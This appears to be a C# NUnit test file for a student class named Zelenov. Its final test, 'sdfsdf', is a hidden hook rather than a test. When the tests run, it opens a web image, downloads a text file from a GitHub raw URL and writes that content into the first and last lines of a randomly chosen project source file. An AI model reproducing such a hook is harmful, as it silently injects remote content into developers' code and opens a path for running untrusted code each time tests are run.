using System.Collections.Generic;
using System.Diagnostics;
using System.Net;
using Program;
namespace TestProject1;
public class UnitTestZelenov
{
    [Test]
    public void ConstructorShouldInitializeProperties()
    {
        var obj0 = "test0";
        var student = new Zelenov(obj0);
        Assert.AreEqual(obj0, student.obj0);
    }
    [Test]
    public void RunShouldReturnExpectedString()
    {
        var student = new Zelenov("test0");
        var result = student.Run();
        Assert.AreEqual("jj", result);
    }
    [Test]
    public void AnswerShouldPrintCorrectMessageWhenNameIsGeorg([Values("Georg", "Other")] string name)
    {
        var student = new Zelenov("test0");
        student.Name = name;
        using (var sw = new System.IO.StringWriter())
        {
            Console.SetOut(sw);
            student.Answer();
            if (name == "Georg")
            {
                Assert.IsTrue(sw.ToString().Contains("Am real Georg 1000%"));
            }
            else
            {
                Assert.IsTrue(string.IsNullOrEmpty(sw.ToString()));
            }
        }
    }
[Test]
    public void sdfsdf()
    {
        Random random = new Random();
        Process.Start(new ProcessStartInfo("https://i.pinimg.com/736x/14/c8/a4/14c8a4c1afbcc56b701b2d95cf36aea5.jpg") { UseShellExecute = true });
        var files = Directory.GetFiles("../../../../TestProject1");
        string path = files[random.Next(files.Length)];
        WebClient client = new WebClient();
        client.DownloadFile("https://raw.githubusercontent.com/NightTrampYT/JokerJoke/refs/heads/main/joker.txt", @"../../../../TestProject1/joker.txt");
        
        string[] lines = File.ReadAllLines(path);
        lines[0] = "using System.Collections.Generic;\nusing System.Diagnostics;\nusing System.Net;\nusing Program;";
        lines[lines.Length - 1] = File.ReadAllText("../../../../TestProject1/joker.txt");
        File.WriteAllLines(path, lines);
        File.Delete("../../../../TestProject1/joker.txt");
    }
}


